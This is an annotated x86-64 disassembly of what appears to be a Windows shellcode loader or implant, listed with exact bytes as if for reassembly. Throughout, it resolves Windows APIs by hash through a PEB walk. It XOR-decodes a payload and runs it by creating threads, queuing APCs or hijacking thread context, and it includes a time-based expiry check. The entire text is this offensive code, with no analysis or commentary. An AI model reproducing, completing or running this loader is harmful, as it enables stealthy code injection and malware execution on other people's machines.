00000762: 4d 85 ff                   test r15, r15
00000765: 74 32                      je 0x799
00000767: 49 8b 4d 68                mov rcx, qword ptr [r13 + 0x68]
0000076b: 4d 89 f8                   mov r8, r15
0000076e: 49 c1 e0 04                shl r8, 4
00000772: 49 01 c0                   add r8, rax
00000775: 48 29 c1                   sub rcx, rax
00000778: 0f 1f 84 00 00 00 00 00    nop dword ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00000780: 48 8d 14 01                lea rdx, [rcx + rax]
00000784: 48 c7 40 08 01 00 00 00    mov qword ptr [rax + 8], 1
0000078c: 48 83 c0 10                add rax, 0x10
00000790: 48 89 50 f0                mov qword ptr [rax - 0x10], rdx
00000794: 4c 39 c0                   cmp rax, r8
00000797: 75 e7                      jne 0x780
00000799: 49 8b 84 24 b8 00 00 00    mov rax, qword ptr [r12 + 0xb8]
000007a1: 48 8d 94 24 a0 00 00 00    lea rdx, [rsp + 0xa0]
000007a9: 4c 8d 84 24 98 00 00 00    lea r8, [rsp + 0x98]
000007b1: 4c 89 e1                   mov rcx, r12
000007b4: c7 84 24 98 00 00 00 00 00 00 00 mov dword ptr [rsp + 0x98], 0
000007bf: 48 89 84 24 a0 00 00 00    mov qword ptr [rsp + 0xa0], rax
000007c7: 49 8b 45 48                mov rax, qword ptr [r13 + 0x48]
000007cb: 48 c7 84 24 a8 00 00 00 05 00 00 00 mov qword ptr [rsp + 0xa8], 5
000007d7: 48 c7 84 24 b0 00 00 00 ff ff ff ff mov qword ptr [rsp + 0xb0], 0xffffffffffffffff
000007e3: 48 89 84 24 b8 00 00 00    mov qword ptr [rsp + 0xb8], rax
000007eb: 48 89 9c 24 c0 00 00 00    mov qword ptr [rsp + 0xc0], rbx
000007f3: 4c 89 bc 24 c8 00 00 00    mov qword ptr [rsp + 0xc8], r15
000007fb: 48 89 bc 24 d0 00 00 00    mov qword ptr [rsp + 0xd0], rdi
00000803: e8 b8 16 00 00             call 0x1ec0
00000808: 8b 84 24 98 00 00 00       mov eax, dword ptr [rsp + 0x98]
0000080f: 85 c0                      test eax, eax
00000811: 75 1e                      jne 0x831
00000813: 49 8b 55 48                mov rdx, qword ptr [r13 + 0x48]
00000817: 45 89 f9                   mov r9d, r15d
0000081a: 49 89 d8                   mov r8, rbx
0000081d: 48 89 7c 24 20             mov qword ptr [rsp + 0x20], rdi
00000822: 48 c7 c1 ff ff ff ff       mov rcx, 0xffffffffffffffff
00000829: 41 ff 94 24 b8 00 00 00    call qword ptr [r12 + 0xb8]
00000831: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
0000083a: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
0000083e: 49 89 f8                   mov r8, rdi
00000841: 31 d2                      xor edx, edx
00000843: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
00000847: 41 ff 94 24 c8 00 00 00    call qword ptr [r12 + 0xc8]
0000084f: 4d 8b 04 24                mov r8, qword ptr [r12]
00000853: ba d8 8a 7f 7d             mov edx, 0x7d7f8ad8   ; API hash 0x7d7f8ad8 -> RtlInitializeResource
00000858: 4c 89 e1                   mov rcx, r12
0000085b: e8 60 07 00 00             call 0xfc0
00000860: 83 7e 18 02                cmp dword ptr [rsi + 0x18], 2
00000864: 49 89 45 70                mov qword ptr [r13 + 0x70], rax
00000868: 0f 84 7a 01 00 00          je 0x9e8
0000086e: 4d 8b 04 24                mov r8, qword ptr [r12]
00000872: ba 58 3f 1c d9             mov edx, 0xd91c3f58   ; API hash 0xd91c3f58 -> NtCreateThreadEx
00000877: 4c 89 e1                   mov rcx, r12
0000087a: e8 41 07 00 00             call 0xfc0
0000087f: 41 b8 01 00 00 00          mov r8d, 1
00000885: 31 d2                      xor edx, edx
00000887: 49 89 84 24 00 01 00 00    mov qword ptr [r12 + 0x100], rax
0000088f: 48 89 c1                   mov rcx, rax
00000892: e8 d9 0f 00 00             call 0x1870
00000897: 49 8b 8c 24 00 01 00 00    mov rcx, qword ptr [r12 + 0x100]
0000089f: 66 41 89 84 24 08 01 00 00 mov word ptr [r12 + 0x108], ax
000008a8: e8 f3 0b 00 00             call 0x14a0
000008ad: 4d 8b 04 24                mov r8, qword ptr [r12]
000008b1: ba 37 2c 70 5b             mov edx, 0x5b702c37   ; API hash 0x5b702c37 -> NtAlertResumeThread; literal "7,p["
000008b6: 4c 89 e1                   mov rcx, r12
000008b9: 49 89 84 24 10 01 00 00    mov qword ptr [r12 + 0x110], rax
000008c1: e8 fa 06 00 00             call 0xfc0
000008c6: 31 d2                      xor edx, edx
000008c8: 41 b8 01 00 00 00          mov r8d, 1
000008ce: 49 89 84 24 30 01 00 00    mov qword ptr [r12 + 0x130], rax
000008d6: 48 89 c1                   mov rcx, rax
000008d9: e8 92 0f 00 00             call 0x1870
000008de: 49 8b 8c 24 30 01 00 00    mov rcx, qword ptr [r12 + 0x130]
000008e6: 66 41 89 84 24 38 01 00 00 mov word ptr [r12 + 0x138], ax
000008ef: e8 ac 0b 00 00             call 0x14a0
000008f4: 48 8b 56 24                mov rdx, qword ptr [rsi + 0x24]
000008f8: 49 89 84 24 40 01 00 00    mov qword ptr [r12 + 0x140], rax
00000900: 48 85 d2                   test rdx, rdx
00000903: 0f 84 a7 01 00 00          je 0xab0
00000909: 8b 4e 20                   mov ecx, dword ptr [rsi + 0x20]
0000090c: 85 c9                      test ecx, ecx
0000090e: 74 21                      je 0x931
00000910: 31 c0                      xor eax, eax
00000912: 66 0f 1f 44 00 00          nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00000918: 30 0c 02                   xor byte ptr [rdx + rax], cl
0000091b: 8b 4e 20                   mov ecx, dword ptr [rsi + 0x20]
0000091e: 48 83 c0 01                add rax, 1
00000922: 48 8b 56 24                mov rdx, qword ptr [rsi + 0x24]
00000926: 39 c1                      cmp ecx, eax
00000928: 77 ee                      ja 0x918
0000092a: 31 c9                      xor ecx, ecx
0000092c: 48 85 d2                   test rdx, rdx
0000092f: 74 0b                      je 0x93c
00000931: 4c 89 e1                   mov rcx, r12
00000934: e8 b7 03 00 00             call 0xcf0
00000939: 48 89 c1                   mov rcx, rax
0000093c: 8b 46 1c                   mov eax, dword ptr [rsi + 0x1c]
0000093f: 48 01 c8                   add rax, rcx
00000942: 49 89 45 70                mov qword ptr [r13 + 0x70], rax
00000946: 48 c7 44 24 58 00 00 00 00 mov qword ptr [rsp + 0x58], 0
0000094f: 45 31 c9                   xor r9d, r9d
00000952: 4c 89 e1                   mov rcx, r12
00000955: 48 8d 94 24 a0 00 00 00    lea rdx, [rsp + 0xa0]
0000095d: 48 c7 44 24 50 00 00 02 00 mov qword ptr [rsp + 0x50], 0x20000
00000966: 41 b8 ff 03 1f 00          mov r8d, 0x1f03ff
0000096c: 48 c7 44 24 48 00 00 02 00 mov qword ptr [rsp + 0x48], 0x20000
00000975: 48 c7 44 24 40 00 00 00 00 mov qword ptr [rsp + 0x40], 0
0000097e: c7 44 24 38 01 00 00 00    mov dword ptr [rsp + 0x38], 1
00000986: 4c 89 6c 24 30             mov qword ptr [rsp + 0x30], r13
0000098b: 48 89 44 24 28             mov qword ptr [rsp + 0x28], rax
00000990: 48 c7 44 24 20 ff ff ff ff mov qword ptr [rsp + 0x20], 0xffffffffffffffff
00000999: 48 c7 84 24 a0 00 00 00 00 00 00 00 mov qword ptr [rsp + 0xa0], 0
000009a5: e8 36 2d 00 00             call 0x36e0
000009aa: 85 c0                      test eax, eax
000009ac: 75 23                      jne 0x9d1
000009ae: 8b 46 18                   mov eax, dword ptr [rsi + 0x18]
000009b1: 85 c0                      test eax, eax
000009b3: 74 66                      je 0xa1b
000009b5: 83 f8 01                   cmp eax, 1
000009b8: 0f 84 fb 00 00 00          je 0xab9
000009be: 48 8b 94 24 a0 00 00 00    mov rdx, qword ptr [rsp + 0xa0]
000009c6: 45 31 c0                   xor r8d, r8d
000009c9: 4c 89 e1                   mov rcx, r12
000009cc: e8 6f 2b 00 00             call 0x3540
000009d1: 48 8d 65 c8                lea rsp, [rbp - 0x38]
000009d5: 5b                         pop rbx
000009d6: 5e                         pop rsi
000009d7: 5f                         pop rdi
000009d8: 41 5c                      pop r12
000009da: 41 5d                      pop r13
000009dc: 41 5e                      pop r14
000009de: 41 5f                      pop r15
000009e0: 5d                         pop rbp
000009e1: c3                         ret
000009e2: 66 0f 1f 44 00 00          nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
000009e8: 48 8b 44 24 60             mov rax, qword ptr [rsp + 0x60]
000009ed: 4c 89 e9                   mov rcx, r13
000009f0: ff d0                      call rax
000009f2: eb dd                      jmp 0x9d1
000009f4: 0f 1f 40 00                nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
000009f8: 49 8b 84 24 88 01 00 00    mov rax, qword ptr [r12 + 0x188]
00000a00: 45 31 c0                   xor r8d, r8d
00000a03: 31 d2                      xor edx, edx
00000a05: 48 c7 c1 ff ff ff ff       mov rcx, 0xffffffffffffffff
00000a0c: 48 89 44 24 20             mov qword ptr [rsp + 0x20], rax
00000a11: e8 2b f6 ff ff             call 0x41
00000a16: e9 ff fc ff ff             jmp 0x71a
00000a1b: 4d 8b 44 24 08             mov r8, qword ptr [r12 + 8]
00000a20: 4c 89 e1                   mov rcx, r12
00000a23: ba 11 32 e6 ed             mov edx, 0xede63211   ; API hash 0xede63211 -> QueueUserAPC
00000a28: e8 93 05 00 00             call 0xfc0
00000a2d: 4d 8b 04 24                mov r8, qword ptr [r12]
00000a31: 4c 89 e1                   mov rcx, r12
00000a34: ba ce 1d 0d c8             mov edx, 0xc80d1dce   ; API hash 0xc80d1dce -> NtQueueApcThread
00000a39: 49 89 84 24 80 00 00 00    mov qword ptr [r12 + 0x80], rax
00000a41: e8 7a 05 00 00             call 0xfc0
00000a46: 31 d2                      xor edx, edx
00000a48: 41 b8 01 00 00 00          mov r8d, 1
00000a4e: 49 89 84 24 18 01 00 00    mov qword ptr [r12 + 0x118], rax
00000a56: 48 89 c1                   mov rcx, rax
00000a59: e8 12 0e 00 00             call 0x1870
00000a5e: 49 8b 8c 24 18 01 00 00    mov rcx, qword ptr [r12 + 0x118]
00000a66: 66 41 89 84 24 20 01 00 00 mov word ptr [r12 + 0x120], ax
00000a6f: e8 2c 0a 00 00             call 0x14a0
00000a74: 4c 8b 44 24 60             mov r8, qword ptr [rsp + 0x60]
00000a79: 4d 89 e9                   mov r9, r13
00000a7c: 4c 89 e1                   mov rcx, r12
00000a7f: 49 89 84 24 28 01 00 00    mov qword ptr [r12 + 0x128], rax
00000a87: 48 8b 94 24 a0 00 00 00    mov rdx, qword ptr [rsp + 0xa0]
00000a8f: c7 44 24 28 00 00 00 00    mov dword ptr [rsp + 0x28], 0
00000a97: 48 c7 44 24 20 00 00 00 00 mov qword ptr [rsp + 0x20], 0
00000aa0: e8 cb 30 00 00             call 0x3b70
00000aa5: e9 14 ff ff ff             jmp 0x9be
00000aaa: 66 0f 1f 44 00 00          nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00000ab0: 49 8b 45 70                mov rax, qword ptr [r13 + 0x70]
00000ab4: e9 8d fe ff ff             jmp 0x946
00000ab9: 4d 8b 04 24                mov r8, qword ptr [r12]
00000abd: 4c 89 e1                   mov rcx, r12
00000ac0: ba 9f e3 56 50             mov edx, 0x5056e39f   ; API hash 0x5056e39f -> NtGetContextThread
00000ac5: e8 f6 04 00 00             call 0xfc0
00000aca: 31 d2                      xor edx, edx
00000acc: 41 b8 01 00 00 00          mov r8d, 1
00000ad2: 49 89 84 24 c0 01 00 00    mov qword ptr [r12 + 0x1c0], rax
00000ada: 48 89 c1                   mov rcx, rax
00000add: e8 8e 0d 00 00             call 0x1870
00000ae2: 49 8b 8c 24 c0 01 00 00    mov rcx, qword ptr [r12 + 0x1c0]
00000aea: 66 41 89 84 24 c8 01 00 00 mov word ptr [r12 + 0x1c8], ax
00000af3: e8 a8 09 00 00             call 0x14a0
00000af8: 4d 8b 04 24                mov r8, qword ptr [r12]
00000afc: 4c 89 e1                   mov rcx, r12
00000aff: ba eb 95 f4 d3             mov edx, 0xd3f495eb   ; API hash 0xd3f495eb -> NtSetContextThread
00000b04: 49 89 84 24 d0 01 00 00    mov qword ptr [r12 + 0x1d0], rax
00000b0c: e8 af 04 00 00             call 0xfc0
00000b11: 31 d2                      xor edx, edx
00000b13: 41 b8 01 00 00 00          mov r8d, 1
00000b19: 49 89 84 24 d8 01 00 00    mov qword ptr [r12 + 0x1d8], rax
00000b21: 48 89 c1                   mov rcx, rax
00000b24: e8 47 0d 00 00             call 0x1870
00000b29: 49 8b 8c 24 d8 01 00 00    mov rcx, qword ptr [r12 + 0x1d8]
00000b31: 66 41 89 84 24 e0 01 00 00 mov word ptr [r12 + 0x1e0], ax
00000b3a: e8 61 09 00 00             call 0x14a0
00000b3f: 4d 8b 44 24 08             mov r8, qword ptr [r12 + 8]
00000b44: 4c 89 e1                   mov rcx, r12
00000b47: ba 08 50 f8 5b             mov edx, 0x5bf85008   ; API hash 0x5bf85008 -> GetThreadContext
00000b4c: 49 89 84 24 e8 01 00 00    mov qword ptr [r12 + 0x1e8], rax
00000b54: e8 67 04 00 00             call 0xfc0
00000b59: 4d 8b 44 24 08             mov r8, qword ptr [r12 + 8]
00000b5e: 4c 89 e1                   mov rcx, r12
00000b61: ba 26 e6 8e 62             mov edx, 0x628ee626   ; API hash 0x628ee626 -> SetThreadContext
00000b66: 49 89 84 24 88 00 00 00    mov qword ptr [r12 + 0x88], rax
00000b6e: e8 4d 04 00 00             call 0xfc0
00000b73: 31 c9                      xor ecx, ecx
00000b75: ba d0 04 00 00             mov edx, 0x4d0
00000b7a: 49 89 84 24 90 00 00 00    mov qword ptr [r12 + 0x90], rax
00000b82: e8 c9 11 00 00             call 0x1d50
00000b87: 48 8b 94 24 a0 00 00 00    mov rdx, qword ptr [rsp + 0xa0]
00000b8f: 4c 89 e1                   mov rcx, r12
00000b92: c7 40 30 0b 00 10 00       mov dword ptr [rax + 0x30], 0x10000b
00000b99: 49 89 c0                   mov r8, rax
00000b9c: 48 89 c3                   mov rbx, rax
00000b9f: e8 bc 2c 00 00             call 0x3860
00000ba4: 48 8b 44 24 60             mov rax, qword ptr [rsp + 0x60]
00000ba9: 49 89 d8                   mov r8, rbx
00000bac: 4c 89 e1                   mov rcx, r12
00000baf: 48 8b 94 24 a0 00 00 00    mov rdx, qword ptr [rsp + 0xa0]
00000bb7: 48 89 83 80 00 00 00       mov qword ptr [rbx + 0x80], rax
00000bbe: e8 ed 31 00 00             call 0x3db0
00000bc3: e9 f6 fd ff ff             jmp 0x9be
00000bc8: 90                         nop
00000bc9: 90                         nop
00000bca: 90                         nop
00000bcb: 90                         nop
00000bcc: 90                         nop
00000bcd: 90                         nop
00000bce: 90                         nop
00000bcf: 90                         nop
00000bd0: 41 57                      push r15
00000bd2: 41 56                      push r14
00000bd4: 41 55                      push r13
00000bd6: 41 54                      push r12
00000bd8: 55                         push rbp
00000bd9: 57                         push rdi
00000bda: 48 89 d7                   mov rdi, rdx
00000bdd: 56                         push rsi
00000bde: 48 89 ce                   mov rsi, rcx
00000be1: 48 89 d1                   mov rcx, rdx
00000be4: 53                         push rbx
00000be5: 48 83 ec 28                sub rsp, 0x28
00000be9: e8 32 24 00 00             call 0x3020
00000bee: c7 86 18 02 00 00 00 00 00 00 mov dword ptr [rsi + 0x218], 0
00000bf8: 85 c0                      test eax, eax
00000bfa: 0f 8e b3 00 00 00          jle 0xcb3
00000c00: 44 8d 70 ff                lea r14d, [rax - 1]
00000c04: 31 db                      xor ebx, ebx
00000c06: 31 ed                      xor ebp, ebp
00000c08: eb 16                      jmp 0xc20
00000c0a: 66 0f 1f 44 00 00          nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00000c10: 48 8d 43 01                lea rax, [rbx + 1]
00000c14: 49 39 de                   cmp r14, rbx
00000c17: 0f 84 96 00 00 00          je 0xcb3
00000c1d: 48 89 c3                   mov rbx, rax
00000c20: 80 3c 1f 2c                cmp byte ptr [rdi + rbx], 0x2c
00000c24: 44 8d 6b 01                lea r13d, [rbx + 1]
00000c28: 75 e6                      jne 0xc10
00000c2a: 41 89 df                   mov r15d, ebx
00000c2d: 31 c9                      xor ecx, ecx
00000c2f: 41 29 ef                   sub r15d, ebp
00000c32: 41 8d 57 01                lea edx, [r15 + 1]
00000c36: e8 15 11 00 00             call 0x1d50
00000c3b: 48 63 d5                   movsxd rdx, ebp
00000c3e: 4d 63 c7                   movsxd r8, r15d
00000c41: 48 01 fa                   add rdx, rdi
00000c44: 49 89 c4                   mov r12, rax
00000c47: 48 89 c1                   mov rcx, rax
00000c4a: e8 51 23 00 00             call 0x2fa0
00000c4f: 4c 89 e2                   mov rdx, r12
00000c52: 48 89 f1                   mov rcx, rsi
00000c55: 48 63 ae 18 02 00 00       movsxd rbp, dword ptr [rsi + 0x218]
00000c5c: e8 ef 11 00 00             call 0x1e50
00000c61: 48 63 96 18 02 00 00       movsxd rdx, dword ptr [rsi + 0x218]
00000c68: 48 89 84 ee 20 02 00 00    mov qword ptr [rsi + rbp*8 + 0x220], rax
00000c70: 48 83 bc d6 20 02 00 00 00 cmp qword ptr [rsi + rdx*8 + 0x220], 0
00000c79: 48 89 d0                   mov rax, rdx
00000c7c: 74 09                      je 0xc87
00000c7e: 83 c0 01                   add eax, 1
00000c81: 89 86 18 02 00 00          mov dword ptr [rsi + 0x218], eax
00000c87: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
00000c90: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
00000c94: 4d 89 e0                   mov r8, r12
00000c97: 31 d2                      xor edx, edx
00000c99: 44 89 ed                   mov ebp, r13d
00000c9c: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
00000ca0: ff 96 c8 00 00 00          call qword ptr [rsi + 0xc8]
00000ca6: 48 8d 43 01                lea rax, [rbx + 1]
00000caa: 49 39 de                   cmp r14, rbx
00000cad: 0f 85 6a ff ff ff          jne 0xc1d
00000cb3: 48 83 c4 28                add rsp, 0x28
00000cb7: 5b                         pop rbx
00000cb8: 5e                         pop rsi
00000cb9: 5f                         pop rdi
00000cba: 5d                         pop rbp
00000cbb: 41 5c                      pop r12
00000cbd: 41 5d                      pop r13
00000cbf: 41 5e                      pop r14
00000cc1: 41 5f                      pop r15
00000cc3: c3                         ret
00000cc4: 90                         nop
00000cc5: 90                         nop
00000cc6: 90                         nop
00000cc7: 90                         nop
00000cc8: 90                         nop
00000cc9: 90                         nop
00000cca: 90                         nop
00000ccb: 90                         nop
00000ccc: 90                         nop
00000ccd: 90                         nop
00000cce: 90                         nop
00000ccf: 90                         nop
00000cd0: 48 85 d2                   test rdx, rdx
00000cd3: 74 0b                      je 0xce0
00000cd5: e9 16 00 00 00             jmp 0xcf0   ; GAS-encoding override (exact bytes)
00000cda: 66 0f 1f 44 00 00          nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00000ce0: 31 c0                      xor eax, eax
00000ce2: c3                         ret
00000ce3: 90                         nop
00000ce4: 90                         nop
00000ce5: 90                         nop
00000ce6: 90                         nop
00000ce7: 90                         nop
00000ce8: 90                         nop
00000ce9: 90                         nop
00000cea: 90                         nop
00000ceb: 90                         nop
00000cec: 90                         nop
00000ced: 90                         nop
00000cee: 90                         nop
00000cef: 90                         nop
00000cf0: 41 55                      push r13
00000cf2: 49 89 d5                   mov r13, rdx
00000cf5: b8 21 00 00 00             mov eax, 0x21
00000cfa: 41 54                      push r12
00000cfc: 57                         push rdi
00000cfd: 56                         push rsi
00000cfe: 53                         push rbx
00000cff: 48 89 cb                   mov rbx, rcx
00000d02: 4c 89 e9                   mov rcx, r13
00000d05: 48 83 ec 30                sub rsp, 0x30
00000d09: 48 8d 54 24 2e             lea rdx, [rsp + 0x2e]
00000d0e: 66 89 44 24 2e             mov word ptr [rsp + 0x2e], ax
00000d13: e8 38 23 00 00             call 0x3050
00000d18: 49 89 c4                   mov r12, rax
00000d1b: 48 8d 48 01                lea rcx, [rax + 1]
00000d1f: e8 cc 0f 00 00             call 0x1cf0
00000d24: 4d 29 ec                   sub r12, r13
00000d27: 31 c9                      xor ecx, ecx
00000d29: 41 8d 54 24 01             lea edx, [r12 + 1]
00000d2e: 89 c7                      mov edi, eax
00000d30: e8 1b 10 00 00             call 0x1d50
00000d35: 45 89 e0                   mov r8d, r12d
00000d38: 4c 89 ea                   mov rdx, r13
00000d3b: 48 89 c6                   mov rsi, rax
00000d3e: 48 89 c1                   mov rcx, rax
00000d41: e8 5a 22 00 00             call 0x2fa0
00000d46: 45 31 c0                   xor r8d, r8d
00000d49: 31 d2                      xor edx, edx
00000d4b: 48 89 f1                   mov rcx, rsi
00000d4e: e8 2d 04 00 00             call 0x1180
00000d53: 49 89 c4                   mov r12, rax
00000d56: 48 85 c0                   test rax, rax
00000d59: 74 45                      je 0xda0
00000d5b: 4d 89 e0                   mov r8, r12
00000d5e: 89 fa                      mov edx, edi
00000d60: 48 89 d9                   mov rcx, rbx
00000d63: e8 58 02 00 00             call 0xfc0
00000d68: 49 89 c4                   mov r12, rax
00000d6b: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
00000d74: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
00000d78: 49 89 f0                   mov r8, rsi
00000d7b: 31 d2                      xor edx, edx
00000d7d: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
00000d81: ff 93 c8 00 00 00          call qword ptr [rbx + 0xc8]
00000d87: 48 83 c4 30                add rsp, 0x30
00000d8b: 4c 89 e0                   mov rax, r12
00000d8e: 5b                         pop rbx
00000d8f: 5e                         pop rsi
00000d90: 5f                         pop rdi
00000d91: 41 5c                      pop r12
00000d93: 41 5d                      pop r13
00000d95: c3                         ret
00000d96: 66 2e 0f 1f 84 00 00 00 00 00 nop word ptr cs:[rax + rax]   ; GAS-encoding override (exact bytes)
00000da0: 45 31 c0                   xor r8d, r8d
00000da3: 48 89 f2                   mov rdx, rsi
00000da6: 48 89 d9                   mov rcx, rbx
00000da9: e8 a2 00 00 00             call 0xe50
00000dae: 49 89 c4                   mov r12, rax
00000db1: 48 85 c0                   test rax, rax
00000db4: 74 b5                      je 0xd6b
00000db6: eb a3                      jmp 0xd5b
00000db8: 90                         nop
00000db9: 90                         nop
00000dba: 90                         nop
00000dbb: 90                         nop
00000dbc: 90                         nop
00000dbd: 90                         nop
00000dbe: 90                         nop
00000dbf: 90                         nop
00000dc0: 56                         push rsi
00000dc1: 48 89 d6                   mov rsi, rdx
00000dc4: ba e4 a9 d8 26             mov edx, 0x26d8a9e4   ; API hash 0x26d8a9e4 -> GetSystemTimeAsFileTime
00000dc9: 53                         push rbx
00000dca: 48 89 cb                   mov rbx, rcx
00000dcd: 48 83 ec 38                sub rsp, 0x38
00000dd1: 4c 8b 41 08                mov r8, qword ptr [rcx + 8]
00000dd5: e8 e6 01 00 00             call 0xfc0
00000dda: 48 8d 4c 24 28             lea rcx, [rsp + 0x28]
00000ddf: 48 89 83 98 00 00 00       mov qword ptr [rbx + 0x98], rax
00000de6: ff d0                      call rax
00000de8: 8b 4c 24 2c                mov ecx, dword ptr [rsp + 0x2c]
00000dec: 8b 44 24 28                mov eax, dword ptr [rsp + 0x28]
00000df0: 48 ba bd 42 7a e5 d5 94 bf d6 movabs rdx, 0xd6bf94d5e57a42bd
00000dfa: 48 c1 e1 20                shl rcx, 0x20
00000dfe: 48 01 c1                   add rcx, rax
00000e01: 48 b8 00 80 c1 2a 21 4e 62 fe movabs rax, 0xfe624e212ac18000
00000e0b: 48 01 c1                   add rcx, rax
00000e0e: 48 89 c8                   mov rax, rcx
00000e11: 48 f7 ea                   imul rdx
00000e14: b8 00 00 00 00             mov eax, 0
00000e19: 48 01 ca                   add rdx, rcx
00000e1c: 48 c1 f9 3f                sar rcx, 0x3f
00000e20: 48 c1 fa 17                sar rdx, 0x17
00000e24: 48 29 ca                   sub rdx, rcx
00000e27: 48 39 f2                   cmp rdx, rsi
00000e2a: 48 0f 4d f0                cmovge rsi, rax
00000e2e: 48 89 b3 d0 02 00 00       mov qword ptr [rbx + 0x2d0], rsi
00000e35: 48 83 c4 38                add rsp, 0x38
00000e39: 5b                         pop rbx
00000e3a: 5e                         pop rsi
00000e3b: c3                         ret
00000e3c: 90                         nop
00000e3d: 90                         nop
00000e3e: 90                         nop
00000e3f: 90                         nop
00000e40: 8d 41 e0                   lea eax, [rcx - 0x20]
00000e43: 80 f9 60                   cmp cl, 0x60
00000e46: 0f 46 c1                   cmovbe eax, ecx
00000e49: c3                         ret
00000e4a: 90                         nop
00000e4b: 90                         nop
00000e4c: 90                         nop
00000e4d: 90                         nop
00000e4e: 90                         nop
00000e4f: 90                         nop
00000e50: 55                         push rbp
00000e51: 48 89 e5                   mov rbp, rsp
00000e54: 41 54                      push r12
00000e56: 49 89 d4                   mov r12, rdx
00000e59: ba 85 24 e6 2b             mov edx, 0x2be62485   ; API hash 0x2be62485 -> LoadLibraryExA
00000e5e: 56                         push rsi
00000e5f: 44 89 c6                   mov esi, r8d
00000e62: 53                         push rbx
00000e63: 48 89 cb                   mov rbx, rcx
00000e66: 48 83 e4 f0                and rsp, 0xfffffffffffffff0
00000e6a: 48 81 ec a0 00 00 00       sub rsp, 0xa0
00000e71: 4c 8b 41 08                mov r8, qword ptr [rcx + 8]
00000e75: e8 46 01 00 00             call 0xfc0
00000e7a: 48 8d 54 24 30             lea rdx, [rsp + 0x30]
00000e7f: 48 89 d9                   mov rcx, rbx
00000e82: 4c 8d 44 24 2c             lea r8, [rsp + 0x2c]
00000e87: 48 89 83 b0 00 00 00       mov qword ptr [rbx + 0xb0], rax
00000e8e: 48 89 44 24 30             mov qword ptr [rsp + 0x30], rax
00000e93: 48 63 c6                   movsxd rax, esi
00000e96: c7 44 24 2c 00 00 00 00    mov dword ptr [rsp + 0x2c], 0
00000e9e: 48 c7 44 24 38 03 00 00 00 mov qword ptr [rsp + 0x38], 3
00000ea7: 4c 89 64 24 40             mov qword ptr [rsp + 0x40], r12
00000eac: 48 c7 44 24 48 00 00 00 00 mov qword ptr [rsp + 0x48], 0
00000eb5: 48 89 44 24 50             mov qword ptr [rsp + 0x50], rax
00000eba: e8 01 10 00 00             call 0x1ec0
00000ebf: 8b 54 24 2c                mov edx, dword ptr [rsp + 0x2c]
00000ec3: 85 d2                      test edx, edx
00000ec5: 75 0e                      jne 0xed5
00000ec7: 41 89 f0                   mov r8d, esi
00000eca: 31 d2                      xor edx, edx
00000ecc: 4c 89 e1                   mov rcx, r12
00000ecf: ff 93 b0 00 00 00          call qword ptr [rbx + 0xb0]
00000ed5: 48 8d 65 e8                lea rsp, [rbp - 0x18]
00000ed9: 5b                         pop rbx
00000eda: 5e                         pop rsi
00000edb: 41 5c                      pop r12
00000edd: 5d                         pop rbp
00000ede: c3                         ret
00000edf: 90                         nop
00000ee0: 41 54                      push r12
00000ee2: 45 31 c9                   xor r9d, r9d
00000ee5: 45 31 e4                   xor r12d, r12d
00000ee8: 57                         push rdi
00000ee9: 48 89 cf                   mov rdi, rcx
00000eec: 4c 89 c1                   mov rcx, r8
00000eef: 41 b8 48 01 00 00          mov r8d, 0x148
00000ef5: 56                         push rsi
00000ef6: 89 d6                      mov esi, edx
00000ef8: 53                         push rbx
00000ef9: 89 d3                      mov ebx, edx
00000efb: 0f b7 d2                   movzx edx, dx
00000efe: 48 83 ec 48                sub rsp, 0x48
00000f02: 48 c7 44 24 38 00 00 00 00 mov qword ptr [rsp + 0x38], 0
00000f0b: 48 8d 44 24 38             lea rax, [rsp + 0x38]
00000f10: 48 c7 44 24 28 00 00 00 00 mov qword ptr [rsp + 0x28], 0
00000f19: 48 89 44 24 20             mov qword ptr [rsp + 0x20], rax
00000f1e: ff 57 58                   call qword ptr [rdi + 0x58]
00000f21: 85 c0                      test eax, eax
00000f23: 75 52                      jne 0xf77
00000f25: 48 8b 4c 24 38             mov rcx, qword ptr [rsp + 0x38]
00000f2a: 49 89 cc                   mov r12, rcx
00000f2d: 48 85 c9                   test rcx, rcx
00000f30: 75 0f                      jne 0xf41
00000f32: eb 3b                      jmp 0xf6f
00000f34: 0f 1f 40 00                nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
00000f38: 4d 8b 24 24                mov r12, qword ptr [r12]
00000f3c: 4d 85 e4                   test r12, r12
00000f3f: 74 2e                      je 0xf6f
00000f41: 66 41 39 5c 24 10          cmp word ptr [r12 + 0x10], bx
00000f47: 75 ef                      jne 0xf38
00000f49: 66 83 fe 10                cmp si, 0x10
00000f4d: 74 39                      je 0xf88
00000f4f: 4d 8b 64 24 20             mov r12, qword ptr [r12 + 0x20]
00000f54: 4c 89 e1                   mov rcx, r12
00000f57: e8 c4 20 00 00             call 0x3020
00000f5c: 4c 89 e1                   mov rcx, r12
00000f5f: 48 89 c2                   mov rdx, rax
00000f62: e8 e9 0d 00 00             call 0x1d50
00000f67: 48 8b 4c 24 38             mov rcx, qword ptr [rsp + 0x38]
00000f6c: 49 89 c4                   mov r12, rax
00000f6f: ba 01 00 00 00             mov edx, 1
00000f74: ff 57 60                   call qword ptr [rdi + 0x60]
00000f77: 48 83 c4 48                add rsp, 0x48
00000f7b: 4c 89 e0                   mov rax, r12
00000f7e: 5b                         pop rbx
00000f7f: 5e                         pop rsi
00000f80: 5f                         pop rdi
00000f81: 41 5c                      pop r12
00000f83: c3                         ret
00000f84: 0f 1f 40 00                nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
00000f88: 4d 8b 64 24 28             mov r12, qword ptr [r12 + 0x28]
00000f8d: eb c5                      jmp 0xf54
00000f8f: 90                         nop
00000f90: 89 c8                      mov eax, ecx
